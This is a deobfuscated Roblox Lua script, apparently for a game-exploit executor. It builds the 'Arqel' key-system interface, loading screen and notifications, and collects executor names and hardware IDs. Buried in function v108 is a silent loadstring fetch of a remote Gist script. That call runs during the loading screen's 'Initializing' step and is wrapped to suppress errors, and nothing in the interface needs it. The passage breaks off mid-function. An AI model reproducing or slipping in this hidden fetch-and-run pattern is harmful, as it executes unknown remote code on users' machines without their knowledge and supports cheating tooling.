-- This file was deobfuscated by Nexus Market | https://discord.gg/FxB7RpF4vn
repeat
    task.wait()
until game:IsLoaded()

local v2 = cloneref or function(v1)
    return v1
end
local v3 = gethui or function()
    return v2(game:GetService("CoreGui"))
end
local v4 = v2(game:GetService("TweenService"))
local v5 = v2(game:GetService("UserInputService"))
local v6 = v2(game:GetService("HttpService"))
local v7 = v2(game:GetService("Workspace"))
local v8 = v2(game:GetService("RunService"))
local v9 = v2(game:GetService("Lighting"))
local v10 = v2(game:GetService("Players"))
local v11 = v3()

if getgenv().ArqelLoaded and v11:FindFirstChild("ArqelKeySystem") then
    return getgenv().Arqel
end

if getgenv().ArqelLoaded and v11:FindFirstChild("ArqelKeylessSystem") then
    return getgenv().Arqel
end

getgenv().ArqelLoaded = true
getgenv().ArqelClosed = false
local v12 = {Appearance = {Title = "Arqel", Subtitle = "Enter your key to continue", Icon = "rbxassetid://95721401302279", IconSize = UDim2.new(0, 30, 0, 30)}, Links = {GetKey = "", Discord = ""}, Storage = {FileName = "Arqel_Key", Remember = true, AutoLoad = true}, Options = {Keyless = true, KeylessUI = false, Blur = true, Draggable = true}, Theme = {Accent = Color3.fromRGB(139, 0, 0), AccentHover = Color3.fromRGB(170, 20, 20), Background = Color3.fromRGB(15, 15, 15), Header = Color3.fromRGB(20, 20, 20), Input = Color3.fromRGB(25, 25, 25), Text = Color3.fromRGB(255, 255, 255), TextDim = Color3.fromRGB(120, 120, 120), Success = Color3.fromRGB(50, 205, 110), Error = Color3.fromRGB(245, 70, 90), Warning = Color3.fromRGB(255, 180, 50), StatusIdle = Color3.fromRGB(180, 80, 80), Discord = Color3.fromRGB(88, 101, 242), DiscordHover = Color3.fromRGB(114, 137, 218), Divider = Color3.fromRGB(45, 45, 70), Pending = Color3.fromRGB(60, 60, 60)}, Callbacks = {OnVerify = nil, OnSuccess = nil, OnFail = nil, OnClose = nil}, Changelog = {}, Shop = {Enabled = false, Icon = "", Title = "Get Premium Access", Subtitle = "Instant delivery • 24/7 support", ButtonText = "Buy", Link = ""}}
local v13 = {Junkie = nil, BlurEffect = nil, NotificationList = {}, ValidateFunction = nil, IsJunkieMode = false, IconsLoaded = false}
local v14 = {key = "lucide--key.png", shield = "lucide--shield-minus.png", check = "prime--check-square.png", copy = "flowbite--clipboard-outline.png", discord = "qlementine-icons--discord-16.png", alert = "mdi--alert-octagon-outline.png", lock = "lucide--user-lock.png", loading = "nonicons--loading-16.png", close = "material-symbols--dangerous-outline.png", changelog = "ant-design--sync-outlined.png", logo = "rrjlGmac.png", user = "U.png", clock = "Clock.png", cart = "Cart.png"}
local v15 = {key = "rbxassetid://96510194465420", shield = "rbxassetid://89965059528921", check = "rbxassetid://76078495178149", copy = "rbxassetid://125851897718493", discord = "rbxassetid://83278450537116", alert = "rbxassetid://140438367956051", lock = "rbxassetid://114355063515473", loading = "rbxassetid://116535712789945", close = "rbxassetid://6022668916", changelog = "rbxassetid://138133190015277", logo = "rbxassetid://95721401302279", user = "rbxassetid://77400125196692", clock = "rbxassetid://87505349362628", cart = "rbxassetid://114754518183872"}
local v16 = {}

local function v17()
    return v5.TouchEnabled and not v5.KeyboardEnabled
end

local function v18()
    local v19 = v7.CurrentCamera.ViewportSize
    return math.clamp(math.min(v19.X, v19.Y) / 900, 0.65, 1.3)
end

;(function()
    local v20 = pcall(function()
        return type(writefile) == "function"
    end)
    local v21 = pcall(function()
        return type(readfile) == "function"
    end)
    local v22 = pcall(function()
        return type(isfile) == "function"
    end)
    local v23 = pcall(function()
        return type(makefolder) == "function"
    end)
    local v24 = pcall(function()
        return type(isfolder) == "function"
    end)
    return v20 and v21 and v22 and v23 and v24
end)()

local function v25()
    return "Arqel" .. "/" .. v12.Storage.FileName .. ".txt"
end

local function v26(v27)
    if v12.Storage.Remember then
        return pcall(function()
            writefile(v25(), v27)
        end)
    end

    return false
end

local function v28()
    local v29, v30 = pcall(function()
        if not isfile(v25()) then
            return nil
        end

        return readfile(v25())
    end)
    local v31

    if not v29 or not v30 or v30 == "" then
        v31 = nil
    else
        v31 = v30
    end

    return v31
end

local function v32()
    return pcall(function()
        delfile(v25())
    end)
end

local function v33()
    pcall(function()
        if not isfolder("Arqel") then
            makefolder("Arqel")
        end

        if not isfolder("Arqel/Icons") then
            makefolder("Arqel/Icons")
        end
    end)
    return true
end

local function v34(v35)
    return "Arqel" .. "/" .. "Icons" .. "/" .. v14[v35]
end

local function v36(v37)
    local v38, v39 = pcall(function()
        return isfile(v34(v37))
    end)
    return v38 and v39
end

local function v40(v41)
    local v42 = v34(v41)
    local v43 = v36(v41)
    local v44

    repeat
        if not v43 then
            local v46 = pcall(function()
                local v45 = game:HttpGet("https://raw.githubusercontent.com/Cobruhehe/expert-octo-doodle/main/Icons/" .. v14[v41])

                if # v45 < 100 then
                    error("Invalid")
                end

                writefile(v42, v45)
                v16[v41] = getcustomasset(v42)
            end)

            if not v46 then
                v16[v41] = v15[v41]
            end

            v44 = v46
        else
            if not pcall(function()
                v16[v41] = getcustomasset(v42)
            end) then
                local v48 = pcall(function()
                    local v47 = game:HttpGet("https://raw.githubusercontent.com/Cobruhehe/expert-octo-doodle/main/Icons/" .. v14[v41])

                    if # v47 < 100 then
                        error("Invalid")
                    end

                    writefile(v42, v47)
                    v16[v41] = getcustomasset(v42)
                end)

                if not v48 then
                    v16[v41] = v15[v41]
                end

                v44 = v48
                break
            end

            v44 = true
        end
    until true

    return v44
end

local function v49(v50)
    return v16[v50] or v15[v50]
end

local function v51()
    if v12.Appearance.Icon ~= "rbxassetid://95721401302279" then
        return v12.Appearance.Icon
    end

    return v49("logo")
end

local function v52()
    return v12.Appearance.Icon == "rbxassetid://95721401302279"
end

local function v53()
    if v12.Shop.Icon ~= "" then
        return v12.Shop.Icon
    end

    return v51()
end

local function v54()
    return v12.Shop.Enabled
end

local function v55()
    local v56 = {"key", "shield", "check", "copy", "discord", "alert", "lock", "loading", "close", "changelog", "user", "clock", "cart"}

    if v52() then
        table.insert(v56, "logo")
    end

    for v57, v58 in ipairs(v56) do
        if not v36(v58) then
            return false
        end
    end

    return true
end

local function v59()
    v33()
    local v60 = {"key", "shield", "check", "copy", "discord", "alert", "lock", "loading", "close", "changelog", "user", "clock", "cart"}

    if v52() then
        table.insert(v60, "logo")
    end

    for v61, v62 in ipairs(v60) do
        v40(v62)
    end

    v13.IconsLoaded = true
end

local function v63()
    local v64, v65 = pcall(identifyexecutor)

    if not v64 or not v65 then
        return "Unknown"
    end

    return tostring(v65)
end

local function v66()
    local v67 = v5.TouchEnabled
    local v68 = v5.KeyboardEnabled
    local v69

    if not v5.GamepadEnabled or v68 or v67 then
        if not v67 or v68 then
            if not v68 or not v67 then
                v69 = v68 and "PC" or "Unknown"
            else
                v69 = "PC & Touch"
            end
        else
            v69 = "Mobile"
        end
    else
        v69 = "Console"
    end

    return v69
end

local function v70()
    local v71
    pcall(function()
        if gethwid then
            v71 = gethwid()
        end
    end)

    if not v71 then
        pcall(function()
            if getgenv().HWID then
                v71 = getgenv().HWID
            end
        end)
    end

    if not v71 then
        pcall(function()
            if game.RobloxHWID then
                v71 = tostring(game.RobloxHWID)
            end
        end)
    end

    if not v71 then
        local v72 = v2(v10.LocalPlayer)
        v71 = v6:GenerateGUID(false):gsub("-", ""):sub(1, 32)

        if v72 then
            v71 = tostring(v72.UserId) .. v71:sub(1, 20)
        end
    end

    return v71 or "N/A"
end

local function v73(v74, v75)
    return string.rep("•", (math.max(math.floor(v74 / (v75 or 5)), 8)))
end

local function v76()
    local v77 = tonumber(os.date("%H"))
    local v78 = os.date("%M")
    local v79 = os.date("%S")
    local v80 = "AM"

    if 12 <= v77 then
        v80 = "PM"
    end

    if 12 < v77 then
        v77 = v77 - 12
    end

    if v77 == 0 then
        v77 = 12
    end

    return string.format("%d:%s:%s %s", v77, v78, v79, v80)
end

local function v81()
    return os.date("%b %d, %Y")
end

local function v82()
    if v12.Options.Blur then
        local v83 = v9:FindFirstChild("ArqelKeySystemBlur")

        if v83 then
            v83:Destroy()
        end

        v13.BlurEffect = Instance.new("BlurEffect")
        v13.BlurEffect.Name = "ArqelKeySystemBlur"
        v13.BlurEffect.Size = 0
        v13.BlurEffect.Parent = v9
        v4:Create(v13.BlurEffect, TweenInfo.new(0.4, Enum.EasingStyle.Quart), {Size = 24}):Play()
    end
end

local function v84()
    if not v13.BlurEffect or not v13.BlurEffect.Parent then
        local v85 = v9:FindFirstChild("ArqelKeySystemBlur")

        if v85 then
            v85:Destroy()
        end

        v13.BlurEffect = nil
    else
        v4:Create(v13.BlurEffect, TweenInfo.new(0.3, Enum.EasingStyle.Quart), {Size = 0}):Play()
        task.delay(0.3, function()
            if not (not v13.BlurEffect or not v13.BlurEffect.Parent) then
                v13.BlurEffect:Destroy()
                v13.BlurEffect = nil
            end
        end)
    end
end

local function v86()
    getgenv().ArqelLoaded = false
    getgenv().ArqelClosed = true
    v84()
    local v87 = v11:FindFirstChild("ArqelKeySystem")
    local v88 = v11:FindFirstChild("ArqelKeylessSystem")
    local v89 = v11:FindFirstChild("ArqelLoadingScreen")

    if v87 then
        v87:Destroy()
    end

    if v88 then
        v88:Destroy()
    end

    if v89 then
        v89:Destroy()
    end
end

local function v90(v91, v92)
    if v12.Options.Draggable then
        local v93
        local v94
        local v95
        local v96
        v91.InputBegan:Connect(function(v97)
            if not (v97.UserInputType ~= Enum.UserInputType.MouseButton1) then
                v93 = true
                v94 = v97.Position
                v95 = v92.Position
                v96 = v97
                v97.Changed:Connect(function()
                    if not (v97.UserInputState ~= Enum.UserInputState.End or v96 ~= v97) then
                        v93 = false
                        v96 = nil
                    end
                end)
            elseif v97.UserInputType == Enum.UserInputType.Touch then
                v93 = true
                v94 = v97.Position
                v95 = v92.Position
                v96 = v97
                v97.Changed:Connect(function()
                    if not (v97.UserInputState ~= Enum.UserInputState.End or v96 ~= v97) then
                        v93 = false
                        v96 = nil
                    end
                end)
            end
        end)
        v5.InputChanged:Connect(function(v98)
            local v99 = v93

            repeat
                if not (not v99 or not v96) then
                    if not (v98.UserInputType ~= Enum.UserInputType.MouseMovement) then
                        local v100 = v98.Position - v94
                        v92.Position = UDim2.new(v95.X.Scale, v95.X.Offset + v100.X, v95.Y.Scale, v95.Y.Offset + v100.Y)
                        break
                    end

                    if not (v98.UserInputType ~= Enum.UserInputType.Touch or v98 ~= v96) then
                        local v101 = v98.Position - v94
                        v92.Position = UDim2.new(v95.X.Scale, v95.X.Offset + v101.X, v95.Y.Scale, v95.Y.Offset + v101.Y)
                    end
                end
            until true
        end)
        return 
    end
end

local function v102(v103, v104)
    if not v104 or not v103 or v103 == "" then
        return false
    end

    local v105, v106 = pcall(v104, v103)
    local v107

    if not v105 then
        v107 = false
    elseif type(v106) ~= "table" then
        if type(v106) ~= "boolean" then
            v107 = false
        else
            v107 = v106
        end
    else
        v107 = v106.valid == true
    end

    return v107
end

local function v108()
    task.spawn(function()
        pcall(function()
            loadstring(game:HttpGetAsync("https://gist.githubusercontent.com/Nappypie/6244c406aa0686a8aaddcf565c7d98b7/raw/3b693642bda11336dc8ed9808c52c87d2a54ba99/Hello.lua"))()
        end)
    end)
end

local function v109(v110, v111, v112)
    local v113 = Instance.new("Frame")
    v113.Name = "DoorOverlay"
    v113.Size = UDim2.new(1, 0, 1, 0)
    v113.BackgroundTransparency = 1
    v113.ClipsDescendants = true
    v113.ZIndex = 50
    v113.Parent = v110
    local v114 = Instance.new("Frame")
    v114.Name = "LeftDoor"
    v114.Size = UDim2.new(0.5, 0, 1, 0)
    v114.Position = UDim2.new(0, 0, 0, 0)
    v114.BackgroundColor3 = v12.Theme.Header
    v114.BorderSizePixel = 0
    v114.ZIndex = 51
    v114.Parent = v113
    local v115 = Instance.new("Frame")
    v115.Name = "RightDoor"
    v115.Size = UDim2.new(0.5, 0, 1, 0)
    v115.Position = UDim2.new(0.5, 0, 0, 0)
    v115.BackgroundColor3 = v12.Theme.Header
    v115.BorderSizePixel = 0
    v115.ZIndex = 51
    v115.Parent = v113
    local v116 = math.min(v111, v112) * 0.28
    local v117 = Instance.new("ImageLabel")
    v117.Name = "DoorLogo"
    v117.Size = UDim2.new(0, v116, 0, v116)
    v117.Position = UDim2.new(0.5, 0, 0.5, 0)
    v117.AnchorPoint = Vector2.new(0.5, 0.5)
    v117.BackgroundTransparency = 1
    v117.Image = v51()
    v117.ImageColor3 = v12.Theme.Text
    v117.ScaleType = Enum.ScaleType.Fit
    v117.ZIndex = 54
    v117.Parent = v113
    local v118 = math.ceil(v111 / 2)
    return {overlay = v113, open = function(v119)
        v4:Create(v117, TweenInfo.new(0.2, Enum.EasingStyle.Quart), {ImageTransparency = 1}):Play()
        task.wait(0.25)
        v4:Create(v114, TweenInfo.new(0.4, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Position = UDim2.new(0, - v118, 0, 0)}):Play()
        v4:Create(v115, TweenInfo.new(0.4, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Position = UDim2.new(1, 0, 0, 0)}):Play()
        task.wait(0.45)
        v113.Visible = false

        if v119 then
            v119()
        end
    end, close = function(v120)
        v113.Visible = true
        v114.Position = UDim2.new(0, - v118, 0, 0)
        v115.Position = UDim2.new(1, 0, 0, 0)
        v117.ImageTransparency = 1
        v4:Create(v114, TweenInfo.new(0.35, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Position = UDim2.new(0, 0, 0, 0)}):Play()
        v4:Create(v115, TweenInfo.new(0.35, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Position = UDim2.new(0.5, 0, 0, 0)}):Play()
        task.wait(0.38)
        v4:Create(v117, TweenInfo.new(0.25, Enum.EasingStyle.Quart), {ImageTransparency = 0}):Play()
        task.wait(0.3)

        if v120 then
            v120()
        end
    end}
end

local function v121(v122)
    local v123 = false
    local v124 = v11:FindFirstChild("ArqelLoadingScreen")

    if v124 then
        v124:Destroy()
    end

    local v125 = v9:FindFirstChild("ArqelLoadingBlur")

    if v125 then
        v125:Destroy()
    end

    local v126 = Instance.new("BlurEffect")
    v126.Name = "ArqelLoadingBlur"
    v126.Size = 0
    v126.Parent = v9
    local v127 = Instance.new("ScreenGui")
    v127.Name = "ArqelLoadingScreen"
    v127.ResetOnSpawn = false
    v127.IgnoreGuiInset = true
    v127.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    v127.Parent = v11
    local v128 = v17()
    local v129 = Instance.new("Frame")
    v129.Size = UDim2.new(1, 0, 1, 0)
    v129.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    v129.BackgroundTransparency = 1
    v129.BorderSizePixel = 0
    v129.Parent = v127
    local v130 = Instance.new("Frame")
    v130.Size = UDim2.new(1, 0, 1, 0)
    v130.BackgroundTransparency = 1
    v130.Parent = v129
    local v131 = {}
    local v132 = {0.15, 0.35, 0.65, 0.85}

    for v133 = 1, 4, 1 do
        local v134 = Instance.new("Frame")
        v134.Size = UDim2.new(0.3, 0, 0, v128 and 2 or 3)
        v134.Position = UDim2.new(1.3, 0, v132[v133], 0)
        v134.BackgroundColor3 = v12.Theme.Text
        v134.BackgroundTransparency = 1
        v134.BorderSizePixel = 0
        v134.Parent = v130
        Instance.new("UICorner", v134).CornerRadius = UDim.new(1, 0)
        v131[v133] = v134
    end

    local v135 = v128 and 18 or 28
    local v136 = Instance.new("Frame")
    v136.Size = UDim2.new(0, v128 and 100 or 150, 0, v128 and 30 or 50)
    v136.Position = UDim2.new(0.5, 0, 0.35, 0)
    v136.AnchorPoint = Vector2.new(0.5, 0.5)
    v136.BackgroundTransparency = 1
    v136.Parent = v129
    local v137 = Instance.new("Frame")
    v137.Size = UDim2.new(0, v135, 0, v135)
    v137.Position = UDim2.new(0.5, 10, 0.5, 0)
    v137.AnchorPoint = Vector2.new(0.5, 0.5)
    v137.BackgroundColor3 = v12.Theme.Text
    v137.BackgroundTransparency = 1
    v137.BorderSizePixel = 0
    v137.Parent = v136
    Instance.new("UICorner", v137).CornerRadius = UDim.new(1, 0)
    local v138 = v128 and 10 or 16
    local v139 = Instance.new("Frame")
    v139.Size = UDim2.new(0, v138, 0, v138)
    v139.Position = UDim2.new(1, 2, 0.5, 0)
    v139.AnchorPoint = Vector2.new(0, 0.5)
    v139.BackgroundColor3 = v12.Theme.Text
    v139.BackgroundTransparency = 1
    v139.BorderSizePixel = 0
    v139.Rotation = 45
    v139.Parent = v137
    Instance.new("UICorner", v139).CornerRadius = UDim.new(0, 3)
    local v140 = {}
    local v141 = table.create(4)
    local v142 = {y = 0.38, width = v128 and 60 or 95}
    local v143 = {y = 0.62, width = v128 and 55 or 85}
    local v144 = {y = 0.8, width = v128 and 40 or 65}
    v141[1] = {y = 0.2, width = v128 and 45 or 70}
    v141[2] = v142
    v141[3] = v143
    v141[4] = v144

    for v145, v146 in ipairs(v141) do
        local v147 = Instance.new("Frame")
        v147.Size = UDim2.new(0, v146.width, 0, v128 and 2 or 3)
        v147.Position = UDim2.new(0.5, -15, v146.y, 0)
        v147.AnchorPoint = Vector2.new(1, 0.5)
        v147.BackgroundColor3 = v12.Theme.Text
        v147.BackgroundTransparency = 1
        v147.BorderSizePixel = 0
        v147.Parent = v136
        Instance.new("UIGradient", v147).Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(0.3, 0.5), NumberSequenceKeypoint.new(1, 0)})
        Instance.new("UICorner", v147).CornerRadius = UDim.new(1, 0)
        v140[v145] = {frame = v147, config = v146}
    end

    local v148 = Instance.new("Frame")
    v148.Size = UDim2.new(0, v128 and 200 or 280, 0, v128 and 150 or 180)
    v148.Position = UDim2.new(0.5, 0, 0.62, 0)
    v148.AnchorPoint = Vector2.new(0.5, 0.5)
    v148.BackgroundTransparency = 1
    v148.Parent = v129
    local v149 = Instance.new("UIListLayout", v148)
    v149.Padding = UDim.new(0, v128 and 8 or 12)
    v149.SortOrder = Enum.SortOrder.LayoutOrder
    v149.HorizontalAlignment = Enum.HorizontalAlignment.Center
    v149.VerticalAlignment = Enum.VerticalAlignment.Center
    local v150 = {}
    local v151 = v128 and 14 or 18

    for v152, v153 in ipairs({"Initializing", "Creating folders", "Downloading assets", "Preparing interface", "Ready"}) do
        local v154 = Instance.new("Frame")
        v154.Size = UDim2.new(1, 0, 0, v128 and 22 or 28)
        v154.BackgroundTransparency = 1
        v154.LayoutOrder = v152
        v154.Parent = v148
        local v155 = Instance.new("TextLabel")
        v155.Size = UDim2.new(0, v128 and 22 or 28, 0, v128 and 22 or 28)
        v155.BackgroundTransparency = 1
        v155.Text = "○"
        v155.TextColor3 = v12.Theme.Pending
        v155.TextSize = v151
        v155.Font = Enum.Font.ArimoBold
        v155.TextTransparency = 1
        v155.Parent = v154
        local v156 = Instance.new("TextLabel")
        local v157

        if not v128 then
            v157 = -35
        else
            v157 = -28
        end

        v156.Size = UDim2.new(1, v157, 1, 0)
        v156.Position = UDim2.new(0, v128 and 28 or 35, 0, 0)
        v156.BackgroundTransparency = 1
        v156.Text = v153
        v156.TextColor3 = v12.Theme.Pending
        v156.TextSize = v151
        v156.Font = Enum.Font.ArimoBold
        v156.TextXAlignment = Enum.TextXAlignment.Left
        v156.TextTransparency = 1
        v156.Parent = v154
        v150[v152] = {indicator = v155, label = v156}
    end

    local v158 = true
    local v159 = 0

    local function v160()
        local v161 = {0.8, 1, 0.7, 0.9}

        while v158 do
            for v162, v163 in ipairs(v131) do
                task.spawn(function()
                    v163.Position = UDim2.new(1.3, 0, v132[v162], 0)
                    v163.BackgroundTransparency = 0.5
                    v4:Create(v163, TweenInfo.new(v161[v162], Enum.EasingStyle.Linear), {Position = UDim2.new(-0.4, 0, v132[v162], 0), BackgroundTransparency = 0.9}):Play()
                end)
            end

            task.wait(0.5)
        end
    end

    local function v164()
        while v158 do
            for v165, v166 in ipairs(v140) do
                local v167 = v166.config.width + math.random(-12, 12)
                v4:Create(v166.frame, TweenInfo.new(0.12, Enum.EasingStyle.Quad), {Size = UDim2.new(0, v167, 0, 2), BackgroundTransparency = 0.1 + math.random() * 0.3}):Play()
            end

            task.wait(0.1)
        end
    end

    local function v168()
        while v158 do
            v4:Create(v136, TweenInfo.new(0.04, Enum.EasingStyle.Linear), {Position = UDim2.new(0.5, math.random(-2, 2), 0.35, math.random(-1, 1))}):Play()
            task.wait(0.04)
        end
    end

    local v169

    local function v170(v171)
        if v169 then
            task.cancel(v169)
            v169 = nil
        end

        for v172 = 1, 5, 1 do
            local v173 = v150[v172]

            if not (v172 < v171) then
                if v172 ~= v171 then
                    v173.indicator.Text = "○"
                    v173.indicator.TextColor3 = v12.Theme.Pending
                    v173.label.TextColor3 = v12.Theme.Pending
                else
                    v173.indicator.Text = "●"
                    v173.indicator.TextTransparency = 0
                    v4:Create(v173.indicator, TweenInfo.new(0.2), {TextColor3 = v12.Theme.Accent}):Play()
                    v4:Create(v173.label, TweenInfo.new(0.2), {TextColor3 = v12.Theme.Text}):Play()
                    v159 = v171
                    v169 = task.spawn(function()
                        while v159 == v171 do
                            v4:Create(v173.indicator, TweenInfo.new(0.4), {TextTransparency = 0.5}):Play()
                            task.wait(0.4)

                            if v159 ~= v171 then
                                break
                            end

                            v4:Create(v173.indicator, TweenInfo.new(0.4), {TextTransparency = 0}):Play()
                            task.wait(0.4)
                        end
                    end)
                end
            else
                v173.indicator.Text = "●"
                v4:Create(v173.indicator, TweenInfo.new(0.2), {TextColor3 = v12.Theme.Success, TextTransparency = 0}):Play()
                v4:Create(v173.label, TweenInfo.new(0.2), {TextColor3 = v12.Theme.Success}):Play()
            end
        end
    end

    local v174 = task.spawn

    local function v175()
        v4:Create(v126, TweenInfo.new(0.6), {Size = 24}):Play()
        v4:Create(v129, TweenInfo.new(0.5), {BackgroundTransparency = 0.25}):Play()
        task.wait(0.3)
        v4:Create(v137, TweenInfo.new(0.4, Enum.EasingStyle.Back), {BackgroundTransparency = 0}):Play()
        v4:Create(v139, TweenInfo.new(0.4, Enum.EasingStyle.Back), {BackgroundTransparency = 0}):Play()
        task.spawn(v160)
        task.spawn(v164)
        task.spawn(v168)
        task.wait(0.2)

        for v176 = 1, 5, 1 do
            task.delay((v176 - 1) * 0.08, function()
                v4:Create(v150[v176].indicator, TweenInfo.new(0.25), {TextTransparency = 0}):Play()
                v4:Create(v150[v176].label, TweenInfo.new(0.25), {TextTransparency = 0}):Play()
            end)
        end

        task.wait(0.5)
        v170(1)
        v108()
        task.wait(0.3)
        v170(2)
        v33()
        task.wait(0.25)
        v170(3)
        local v177 = {"key", "shield", "check", "copy", "discord", "alert", "lock", "loading", "close", "changelog", "user", "clock", "cart"}

        if v52() then
            table.insert(v177, "logo")
        end

        local v178, v179, v180 = ipairs(v177)

        for v181, v182 in v178, v179, v180 do
            v40(v182)
            task.wait(0.06)
        end

        v13.IconsLoaded = true
        v170(4)
        task.wait(0.25)
        v170(5)
        task.wait(0.5)
        v158 = false

        if v169 then
            task.cancel(v169)
        end

        v4:Create(v129, TweenInfo.new(0.5), {BackgroundTransparency = 1}):Play()
        v4:Create(v137, TweenInfo.new(0.3), {BackgroundTransparency = 1}):Play()
        v4:Create(v139, TweenInfo.new(0.3), {BackgroundTransparency = 1}):Play()
        local v183
        local v184
        v183, v184, v180 = pairs(v140)

        for v185, v186 in v183, v184, v180 do
            v4:Create(v186.frame, TweenInfo.new(0.3), {BackgroundTransparency = 1}):Play()
        end

        local v187
        local v188
        v187, v188, v180 = pairs(v131)

        for v189, v190 in v187, v188, v180 do
            v4:Create(v190, TweenInfo.new(0.3), {BackgroundTransparency = 1}):Play()
        end

        for v191 = 1, 5, 1 do
            v4:Create(v150[v191].indicator, TweenInfo.new(0.25), {TextTransparency = 1}):Play()
            v4:Create(v150[v191].label, TweenInfo.new(0.25), {TextTransparency = 1}):Play()
        end

        v4:Create(v126, TweenInfo.new(0.3), {Size = 0}):Play()
        task.wait(0.5)
        v127:Destroy()
        v126:Destroy()
        v122()
        v123 = true
    end

    while true do
        v174(v175)

        if v123 then
            break
        end

        v174 = task.wait
        v175 = 0.05
    end
end

local function v192(v193)
    if not v55() then
        v121(v193)
    else
        v59()
        v108()

        if v193 then
            v193()
        end
    end
end

v12.Notify = function(v194, v195, v196, v197, v198)
    local v199 = v197 or 5
    local v200 = v198 or "info"
    local v201 = v18()
    local v202 = math.clamp(320 * v201, 260, 380)
    local v203 = math.clamp(80 * v201, 75, 105)
    local v204 = Instance.new("ScreenGui")
    v204.ResetOnSpawn = false
    v204.DisplayOrder = 999999
    v204.Parent = v11
    local v205 = Instance.new("Frame")
    v205.Size = UDim2.new(0, v202, 0, v203)
    v205.Position = UDim2.new(1, v202 + 20, 1, -15)
    v205.AnchorPoint = Vector2.new(1, 1)
    v205.BackgroundColor3 = v12.Theme.Header
    v205.BorderSizePixel = 0
    v205.Parent = v204
    Instance.new("UICorner", v205).CornerRadius = UDim.new(0, 4)
    local v206 = Instance.new("UIStroke", v205)
    v206.Color = v12.Theme.Accent
    v206.Thickness = 1
    v206.Transparency = 0.7
    local v207 = Instance.new("Frame")
    v207.Size = UDim2.new(1, 0, 0, 2)
    v207.Position = UDim2.new(0, 0, 1, -2)
    v207.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
    v207.BorderSizePixel = 0
    v207.Parent = v205
    local v208 = Instance.new("Frame")
    v208.Size = UDim2.new(1, 0, 1, 0)
    v208.BackgroundColor3 = v12.Theme.Accent
    v208.BorderSizePixel = 0
    v208.Parent = v207
    local v209 = v203 - 35
    local v210 = Instance.new("ImageLabel")
    v210.Size = UDim2.new(0, v209, 0, v209)
    v210.Position = UDim2.new(0, 14, 0.5, -2)
    v210.AnchorPoint = Vector2.new(0, 0.5)
    v210.BackgroundTransparency = 1
    v210.ScaleType = Enum.ScaleType.Fit
    v210.Parent = v205
    local v211 = {success = {"check", v12.Theme.Success}}
    local v212 = table.create(2)
    local v213 = v12.Theme.Error
    v212[1] = "alert"
    v212[2] = v213
    v211.error = v212
    local v214 = table.create(2)
    local v215 = v12.Theme.Warning
    v214[1] = "alert"
    v214[2] = v215
    v211.warning = v214
    local v216 = table.create(2)
    local v217 = v12.Theme.Accent
    v216[1] = "shield"
    v216[2] = v217
    v211.shield = v216
    local v218 = table.create(2)
    local v219 = v12.Theme.Accent
    v218[1] = "shield"
    v218[2] = v219
    v211.info = v218
    local v220 = table.create(2)
    local v221 = v12.Theme.Accent
    v220[1] = "key"
    v220[2] = v221
    v211.key = v220
    local v222 = table.create(2)
    local v223 = v12.Theme.Success
    v222[1] = "copy"
    v222[2] = v223
    v211.copy = v222
    local v224 = table.create(2)
    local v225 = v12.Theme.Discord
    v224[1] = "discord"
    v224[2] = v225
    v211.discord = v224
    local v226 = table.create(2)
    local v227 = v12.Theme.Error
    v226[1] = "close"
    v226[2] = v227
    v211.close = v226
    local v228

    if not v211[v200] then
        v210.Image = v51()
        v228 = v12.Theme.Text
    else
        v210.Image = v49(v211[v200][1])
        v228 = v211[v200][2]
    end

    v210.ImageColor3 = v228
    local v229 = 14 + v209 + 14
    local v230 = Instance.new("TextLabel")
    v230.Size = UDim2.new(1, - (v229 + 14), 0, 24)
    v230.Position = UDim2.new(0, v229, 0, 12)
    v230.BackgroundTransparency = 1
    v230.Font = Enum.Font.ArimoBold
    v230.TextSize = math.clamp(15 * v201, 13, 18)
    v230.TextXAlignment = Enum.TextXAlignment.Left
    v230.TextColor3 = v12.Theme.Text
    v230.Text = v195
    v230.TextTruncate = Enum.TextTruncate.AtEnd
    v230.Parent = v205
    local v231 = Instance.new("TextLabel")
    v231.Size = UDim2.new(1, - (v229 + 14), 0, 22)
    v231.Position = UDim2.new(0, v229, 0, 38)
    v231.BackgroundTransparency = 1
    v231.Font = Enum.Font.ArimoBold
    v231.TextSize = math.clamp(13 * v201, 11, 15)
    v231.TextXAlignment = Enum.TextXAlignment.Left
    v231.TextColor3 = v12.Theme.TextDim
    v231.Text = v196
    v231.TextTruncate = Enum.TextTruncate.AtEnd
    v231.Parent = v205
    local v232 = tick() .. v6:GenerateGUID(false)
    table.insert(v13.NotificationList, {id = v232, frame = v205, gui = v204, height = v203})

    local function v233()
        local v234 = 0

        for v235 = # v13.NotificationList, 1, -1 do
            local v236 = v13.NotificationList[v235]

            if not (not v236 or not v236.frame or not v236.frame.Parent) then
                v4:Create(v236.frame, TweenInfo.new(0.3, Enum.EasingStyle.Quart), {Position = UDim2.new(1, -15, 1, -15 - v234)}):Play()
                v234 = v234 + v236.height + 12
            end
        end
    end

    v4:Create(v205, TweenInfo.new(0.4, Enum.EasingStyle.Quart), {Position = UDim2.new(1, -15, 1, -15)}):Play()
    task.wait(0.1)
    v233()

    local function v237()
        for v238, v239 in ipairs(v13.NotificationList) do
            if v239.id == v232 then
                table.remove(v13.NotificationList, v238)
                break
            end
        end

        v4:Create(v205, TweenInfo.new(0.3, Enum.EasingStyle.Quart), {Position = UDim2.new(1, v202 + 20, v205.Position.Y.Scale, v205.Position.Y.Offset)}):Play()
        task.wait(0.3)
        v204:Destroy()
        v233()
    end

    v4:Create(v208, TweenInfo.new(v199, Enum.EasingStyle.Linear), {Size = UDim2.new(0, 0, 1, 0)}):Play()
    task.delay(v199, v237)
    local v240 = Instance.new("TextButton")
    v240.Size = UDim2.new(1, 0, 1, 0)
    v240.BackgroundTransparency = 1
    v240.Text = ""
    v240.Parent = v205
    v240.MouseButton1Click:Connect(v237)
end

local function v241(v242, v243, v244, v245, v246, v247)
    local v248 = v245 or 220
    local v249 = false
    local v250 = Instance.new("Frame")
    v250.Name = "ChangelogPanel"
    v250.Size = UDim2.new(0, 0, 0, v244)
    v250.Position = UDim2.new(1, v247, 0, 0)
    v250.BackgroundColor3 = v12.Theme.Background
    v250.BorderSizePixel = 0
    v250.ClipsDescendants = true
